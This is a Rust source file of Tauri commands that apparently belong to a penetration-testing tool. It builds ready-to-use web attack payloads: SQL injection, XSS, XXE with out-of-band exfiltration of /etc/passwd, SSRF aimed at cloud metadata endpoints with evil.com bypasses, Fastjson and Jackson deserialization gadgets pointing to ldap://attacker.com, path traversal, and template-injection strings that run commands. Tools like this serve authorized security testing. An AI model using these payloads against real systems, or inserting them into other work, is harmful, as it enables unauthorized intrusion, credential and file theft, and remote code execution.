fn quote_char(quote: &str) -> char {
    match quote {
        "double" => '"',
        "none" => '\0',
        _ => '\'',
    }
}

fn sqli_prefix(quote: &str, value: &str) -> String {
    let q = quote_char(quote);
    if q == '\0' {
        return value.to_string();
    }
    format!("{q}{value}{q}")
}

fn sqli_comment(db: &str) -> &'static str {
    match db {
        "mssql" => "--",
        "oracle" => "--",
        _ => "#",
    }
}

#[tauri::command]
pub fn sqli_payload_build(
    mode: &str,
    db: &str,
    quote: &str,
    columns: u32,
    table: &str,
    sleep_secs: u32,
    value: &str,
) -> Result<String, String> {
    let prefix = sqli_prefix(quote, value);
    let q = quote_char(quote);
    let comment = sqli_comment(db);
    let cols = columns.max(1);
    let table = if table.trim().is_empty() {
        "users"
    } else {
        table.trim()
    };
    let sleep = sleep_secs.max(1);

    let mut out = Vec::new();

    match mode {
        "boolean" => {
            if q != '\0' {
                out.push(format!("{prefix} OR {q}1{q}={q}1{comment}"));
                out.push(format!("{prefix} OR 1=1{comment}"));
                out.push(format!("{prefix} OR {q}a{q}={q}a{comment}"));
            } else {
                out.push(format!("{prefix} OR 1=1"));
            }
            if db == "mysql" || db == "generic" {
                out.push(format!("{prefix} AND 1=1{comment}"));
                out.push(format!("admin{q}--"));
            }
        }
        "union" => {
            let nulls = (1..=cols)
                .map(|i| i.to_string())
                .collect::<Vec<_>>()
                .join(",");
            let null_cols = (0..cols).map(|_| "NULL").collect::<Vec<_>>().join(",");
            out.push(format!("{prefix} UNION SELECT {null_cols}{comment}"));
            out.push(format!("-1{q} UNION SELECT {null_cols}{comment}"));
            out.push(format!("{prefix} UNION SELECT {nulls} FROM {table}{comment}"));
            if db == "mysql" {
                out.push(format!(
                    "-1{q} UNION SELECT 1,concat(user(),0x3a,database()),3{comment}"
                ));
            }
        }
        "error" => match db {
            "mysql" => {
                out.push(format!(
                    "{prefix} AND updatexml(1,concat(0x7e,version(),0x7e),1){comment}"
                ));
                out.push(format!(
                    "{prefix} AND extractvalue(1,concat(0x7e,database(),0x7e)){comment}"
                ));
                out.push(format!(
                    "{prefix} AND (SELECT 1 FROM (SELECT count(*),concat(version(),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a){comment}"
                ));
            }
            "mssql" => {
                out.push(format!("{prefix}; SELECT 1/0{comment}"));
                out.push(format!("{prefix} AND 1=CONVERT(int,@@version){comment}"));
            }
            "pg" => {
                out.push(format!("{prefix} AND 1=CAST(version() AS int){comment}"));
            }
            other => return Err(format!("Error-based SQLi not supported for: {other}")),
        },
        "time" => match db {
            "mysql" => out.push(format!("{prefix} AND SLEEP({sleep}){comment}")),
            "mssql" => out.push(format!("{prefix}; WAITFOR DELAY '0:0:{sleep}'{comment}")),
            "pg" => out.push(format!("{prefix}; SELECT pg_sleep({sleep}){comment}")),
            "oracle" => out.push(format!("{prefix} AND DBMS_PIPE.RECEIVE_MESSAGE('a',{sleep})=1{comment}")),
            other => return Err(format!("Time-based SQLi not supported for: {other}")),
        },
        "order" => {
            for i in 1..=cols.max(10) {
                out.push(format!("{prefix} ORDER BY {i}{comment}"));
            }
        }
        "stacked" => match db {
            "mysql" => out.push(format!("{prefix}; SELECT SLEEP({sleep}){comment}")),
            "mssql" => out.push(format!("{prefix}; WAITFOR DELAY '0:0:{sleep}'{comment}")),
            "pg" => out.push(format!("{prefix}; SELECT pg_sleep({sleep}){comment}")),
            other => return Err(format!("Stacked queries not supported for: {other}")),
        },
        other => return Err(format!("Unknown SQLi mode: {other}")),
    }

    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn xss_payload_build(context: &str, code: &str, tag: &str, event: &str) -> Result<String, String> {
    let code = if code.trim().is_empty() { "alert(1)" } else { code.trim() };
    let tag = if tag.trim().is_empty() { "img" } else { tag.trim() };
    let event = if event.trim().is_empty() { "onerror" } else { event.trim() };

    let mut out = Vec::new();

    match context {
        "html" => {
            out.push(format!("<script>{code}</script>"));
            out.push(format!("<{tag} src=x {event}={code}>"));
            out.push(format!("<svg/onload={code}>"));
            out.push(format!("<body {event}={code}>"));
            out.push(format!("<details open ontoggle={code}>"));
            out.push(format!("<iframe src=\"javascript:{code}\">"));
        }
        "attribute" => {
            out.push(format!("\" {event}={code} x=\""));
            out.push(format!("' {event}={code} x='"));
            out.push(format!("\" autofocus {event}={code} x=\""));
            out.push(format!("'><script>{code}</script><x x='"));
        }
        "js" => {
            out.push(format!("';{code}//"));
            out.push(format!("\";{code}//"));
            out.push(format!("</script><script>{code}</script>"));
            out.push(format!("`-{code}-`"));
        }
        "url" => {
            out.push(format!("javascript:{code}"));
            out.push(format!("data:text/html,<script>{code}</script>"));
            out.push(format!("javascript:/*--></script><{tag} {event}={code}//*/"));
        }
        "all" => {
            for ctx in ["html", "attribute", "js", "url"] {
                let section = xss_payload_build(ctx, code, tag, event)?;
                out.push(format!("=== {ctx} ===\n{section}"));
            }
            return Ok(out.join("\n\n"));
        }
        other => return Err(format!("Unknown XSS context: {other}")),
    }

    Ok(out.join("\n"))
}

#[tauri::command]
pub fn xxe_payload_build(mode: &str, target: &str, entity_name: &str) -> Result<String, String> {
    let target = target.trim();
    let entity = if entity_name.trim().is_empty() {
        "xxe"
    } else {
        entity_name.trim()
    };

    if target.is_empty() {
        return Err("请填写目标路径或 URL".into());
    }

    let mut out = Vec::new();

    match mode {
        "file" => {
            out.push(format!(
                "<!DOCTYPE foo [<!ENTITY {entity} SYSTEM \"file://{target}\">]><foo>&{entity};</foo>"
            ));
            out.push(format!(
                "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY {entity} SYSTEM \"file://{target}\">]><root>&{entity};</root>"
            ));
        }
        "http" => {
            out.push(format!(
                "<!DOCTYPE foo [<!ENTITY {entity} SYSTEM \"{target}\">]><foo>&{entity};</foo>"
            ));
        }
        "parameter" => {
            out.push(format!(
                "<!DOCTYPE foo [<!ENTITY % dtd SYSTEM \"{target}\"> %dtd;]><foo>test</foo>"
            ));
            out.push(format!(
                "<!ENTITY % file SYSTEM \"file:///etc/passwd\"><!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM '{target}?%file;'>\"> %eval; %exfil;"
            ));
        }
        "xinclude" => {
            out.push(format!(
                "<foo xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"file://{target}\"/></foo>"
            ));
        }
        "svg" => {
            out.push(format!(
                "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\"><image xlink:href=\"file://{target}\"/></svg>"
            ));
        }
        other => return Err(format!("Unknown XXE mode: {other}")),
    }

    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn ssrf_payload_build(
    host: &str,
    port: u16,
    protocol: &str,
    include_bypass: bool,
) -> Result<String, String> {
    let host = host.trim();
    if host.is_empty() {
        return Err("请填写目标 host 或 IP".into());
    }

    let proto = if protocol.trim().is_empty() {
        "http"
    } else {
        protocol.trim()
    };
    let port_suffix = if port == 0 { String::new() } else { format!(":{port}") };

    let mut out = vec![
        format!("{proto}://{host}{port_suffix}/"),
        format!("{proto}://127.0.0.1{port_suffix}/"),
        format!("{proto}://localhost{port_suffix}/"),
        format!("{proto}://[::1]{port_suffix}/"),
        format!("{proto}://0.0.0.0{port_suffix}/"),
        format!("file:///etc/passwd"),
        format!("gopher://127.0.0.1:6379/_INFO"),
        format!("http://169.254.169.254/latest/meta-data/"),
        format!("http://metadata.google.internal/computeMetadata/v1/"),
    ];

    if include_bypass {
        out.push(format!("{proto}://127.1{port_suffix}/"));
        out.push(format!("{proto}://2130706433{port_suffix}/"));
        out.push(format!("{proto}://0x7f000001{port_suffix}/"));
        out.push(format!("{proto}://0177.0.0.1{port_suffix}/"));
        out.push(format!("{proto}://127.0.0.1.nip.io{port_suffix}/"));
        out.push(format!("{proto}://{host}@{host}{port_suffix}/"));
        out.push(format!("{proto}://{host}%40evil.com{port_suffix}/"));
        out.push(format!("{proto}://evil.com#{host}{port_suffix}/"));
        out.push(format!("{proto}://{host}{port_suffix}@evil.com/"));
        out.push(format!("{proto}://{host}{port_suffix}%23@evil.com/"));
    }

    Ok(out.join("\n"))
}

#[tauri::command]
pub fn fastjson_payload_build(gadget: &str, jndi_url: &str, class_name: &str, field: &str) -> Result<String, String> {
    let jndi = if jndi_url.trim().is_empty() {
        "ldap://attacker.com/Exploit"
    } else {
        jndi_url.trim()
    };
    let class_name = if class_name.trim().is_empty() {
        "com.sun.rowset.JdbcRowSetImpl"
    } else {
        class_name.trim()
    };
    let field = if field.trim().is_empty() { "x" } else { field.trim() };

    let mut out = Vec::new();

    match gadget {
        "jdbcrowset" => {
            out.push(format!(
                r#"{{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"{jndi}","autoCommit":true}}"#
            ));
        }
        "basic" => {
            out.push(format!(r#"{{"@type":"java.net.Inet4Address","val":"{jndi}"}}"#));
            out.push(format!(r#"{{"@type":"java.net.Inet6Address","val":"{jndi}"}}"#));
        }
        "autotype" => {
            out.push(format!(r#"{{"@type":"{class_name}","{field}":"{jndi}"}}"#));
            out.push(format!(
                r#"{{"@type":"L{class_name};","{field}":"{jndi}"}}"#
            ));
        }
        "expect" => {
            out.push(format!(
                r#"{{"@type":"org.apache.ibatis.datasource.jndi.JndiDataSourceFactory","properties":{{"@type":"java.util.HashMap","data_source":"{jndi}"}}}}"#
            ));
        }
        "templates" => {
            out.push(format!(
                r#"{{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["yv66vg..."],"_name":"a","_tfactory":{{}},"_outputProperties":{{}}}}"#
            ));
            out.push("// TemplatesImpl 需替换 _bytecodes 为恶意 class 的 Base64".into());
        }
        "bypass1247" => {
            out.push(format!(
                r#"{{"x":{{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}},"y":{{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"{jndi}","autoCommit":true}}}}"#
            ));
            out.push(format!(
                r#"{{"@type":"LLcom.sun.rowset.JdbcRowSetImpl;;","dataSourceName":"{jndi}","autoCommit":true}}"#
            ));
        }
        "jndi" => {
            out.push(format!(
                r#"{{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"{jndi}","autoCommit":true}}"#
            ));
            out.push(format!(
                r#"{{"@type":"org.apache.shiro.jndi.JndiObjectFactory","resourceName":"{jndi}"}}"#
            ));
            out.push(format!(
                r#"{{"@type":"org.apache.shiro.realm.jndi.JndiRealmFactory","jndiNames":["{jndi}"]}}"#
            ));
        }
        "all" => {
            for g in ["jdbcrowset", "basic", "autotype", "expect", "bypass1247", "jndi"] {
                let section = fastjson_payload_build(g, jndi, class_name, field)?;
                out.push(format!("=== {g} ===\n{section}"));
            }
            return Ok(out.join("\n\n"));
        }
        other => return Err(format!("Unknown Fastjson gadget: {other}")),
    }

    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn lfi_payload_build(path: &str, depth: u32, encoding: &str) -> Result<String, String> {
    let path = path.trim();
    let file = if path.is_empty() { "/etc/passwd" } else { path };
    let depth = depth.max(1).min(12);
    let prefix = "../".repeat(depth as usize);

    let mut out = vec![
        format!("{prefix}{file}"),
        format!("..\\..\\..\\{file}"),
        format!("/proc/self/environ"),
        format!("file://{file}"),
        format!("php://filter/convert.base64-encode/resource={file}"),
        format!("....//....//....//{file}"),
    ];

    match encoding {
        "url" | "all" => {
            out.push(format!("{}etc/passwd", urlencoding::encode(&prefix)));
        }
        _ => {}
    }
    if encoding == "double" || encoding == "all" {
        let raw = format!("{prefix}{file}");
        let encoded = urlencoding::encode(&raw);
        out.push(urlencoding::encode(&encoded).to_string());
    }
    if encoding == "utf8" || encoding == "all" {
        out.push(format!("..%c0%af..%c0%af{file}"));
    }

    Ok(out.join("\n"))
}

#[tauri::command]
pub fn ssti_payload_build(engine: &str, expression: &str) -> Result<String, String> {
    let expr = if expression.trim().is_empty() {
        "7*7"
    } else {
        expression.trim()
    };

    let mut out = Vec::new();

    match engine {
        "jinja2" | "flask" => {
            out.push(format!("{{{{{expr}}}}}"));
            out.push(format!("{{{{config}}}}"));
            out.push(format!("{{{{self.__class__.__mro__}}}}"));
            out.push(format!("{{{{request.application.__globals__}}}}"));
            out.push(format!("{{{{''.__class__.__mro__[1].__subclasses__()}}}}"));
        }
        "freemarker" => {
            out.push(format!("${{{expr}}}"));
            out.push("${\"freemarker.template.utility.Execute\"?new()(\"id\")}".into());
        }
        "velocity" => {
            out.push(format!("#set($x={expr})$x"));
            out.push("#set($rt=$class.forName('java.lang.Runtime'))".into());
        }
        "thymeleaf" => {
            out.push(format!("__${{{expr}}}__::.x"));
            out.push("${T(java.lang.Runtime).getRuntime().exec('id')}".into());
        }
        "mako" => {
            out.push(format!("${{{expr}}}"));
            out.push("${{self.module.cache.util.os.system('id')}}".into());
        }
        "erb" => {
            out.push(format!("<%= {expr} %>"));
            out.push("<%= system('id') %>".into());
        }
        "pebble" => {
            out.push(format!("{{{{ {expr} }}}}"));
        }
        "all" => {
            for e in ["jinja2", "freemarker", "velocity", "thymeleaf", "mako", "erb"] {
                let section = ssti_payload_build(e, expr)?;
                out.push(format!("=== {e} ===\n{section}"));
            }
            return Ok(out.join("\n\n"));
        }
        other => return Err(format!("Unknown SSTI engine: {other}")),
    }

    Ok(out.join("\n"))
}

#[tauri::command]
pub fn jackson_payload_build(gadget: &str, class_name: &str, jndi_url: &str) -> Result<String, String> {
    let class_name = if class_name.trim().is_empty() {
        "com.sun.rowset.JdbcRowSetImpl"
    } else {
        class_name.trim()
    };
    let jndi = if jndi_url.trim().is_empty() {
        "ldap://attacker.com/Exploit"
    } else {
        jndi_url.trim()
    };

    let mut out = Vec::new();

    match gadget {
        "defaulttyping" => {
            out.push(format!(
                r#"["{class_name}",{{"dataSourceName":"{jndi}","autoCommit":true}}]"#
            ));
            out.push(r#"{"@class":"java.lang.ProcessBuilder","command":["id"]}"#.into());
        }
        "polymorphic" => {
            out.push(format!(
                r#"[["{class_name}",{{"dataSourceName":"{jndi}","autoCommit":true}}]]"#
            ));
        }
        "spring" => {
            out.push(format!(
                r#"{{"@class":"org.springframework.context.support.ClassPathXmlApplicationContext","configLocation":"{jndi}"}}"#
            ));
        }
        other => return Err(format!("Unknown Jackson gadget: {other}")),
    }

    Ok(out.join("\n\n"))
}
